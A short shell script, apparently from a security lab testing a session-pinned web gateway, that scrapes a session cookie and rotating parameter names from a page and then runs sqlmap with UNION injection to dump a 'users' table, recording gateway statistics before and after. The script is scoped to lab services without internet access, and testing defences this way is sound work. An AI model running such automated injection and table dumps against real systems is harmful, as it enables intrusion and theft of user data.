#!/bin/sh
# M5b sqlmap against a session-pinned door, run INSIDE the attacker container.
# Usage: m5b_sqlmap_sp.sh <BASE_URL> <LABEL>
# Scope: only lab gateways by service name. No internet (noegress, egress OFF).
set -u
BASE="$1"; LABEL="$2"
W=/tmp/m5b_sqlsp_$$
mkdir -p "$W"

parse_tokens() {
  python3 -I - "$1" <<'PY'
import re,sys
html=open(sys.argv[1]).read()
m=re.search(r"\?(s_[0-9a-f]+)=(s_[0-9a-f]+)&(s_[0-9a-f]+)=1", html)
print(m.group(1),m.group(2),m.group(3))
PY
}

echo "################ M5b SQLMAP : $LABEL ($BASE) ################"
echo "[stats BEFORE] $(curl -s $BASE/_gw/stats)"
rm -f "$W/jar.txt"
curl -s -c "$W/jar.txt" "$BASE/index.php" > "$W/home.html"
SID=$(python3 -I - "$W/jar.txt" <<'PY'
import sys
for l in open(sys.argv[1]):
    if 'SID' in l:
        print(l.split()[-1]); break
PY
)
set -- $(parse_tokens "$W/home.html")
PAGE=$1; LOOKUP=$2; ID=$3
echo "[mapped] SID=$SID page=$PAGE lookup=$LOOKUP id=$ID"
URL="$BASE/index.php?$PAGE=$LOOKUP&$ID=1"
echo "[sqlmap target] $URL (-p $ID)"
sqlmap -u "$URL" -p "$ID" --cookie="SID=$SID" \
  --dbms=sqlite --technique=U --batch --flush-session \
  --dump -T users 2>&1 | tail -45
echo "[stats AFTER] $(curl -s $BASE/_gw/stats)"
echo "################ DONE ################"
rm -rf "$W"
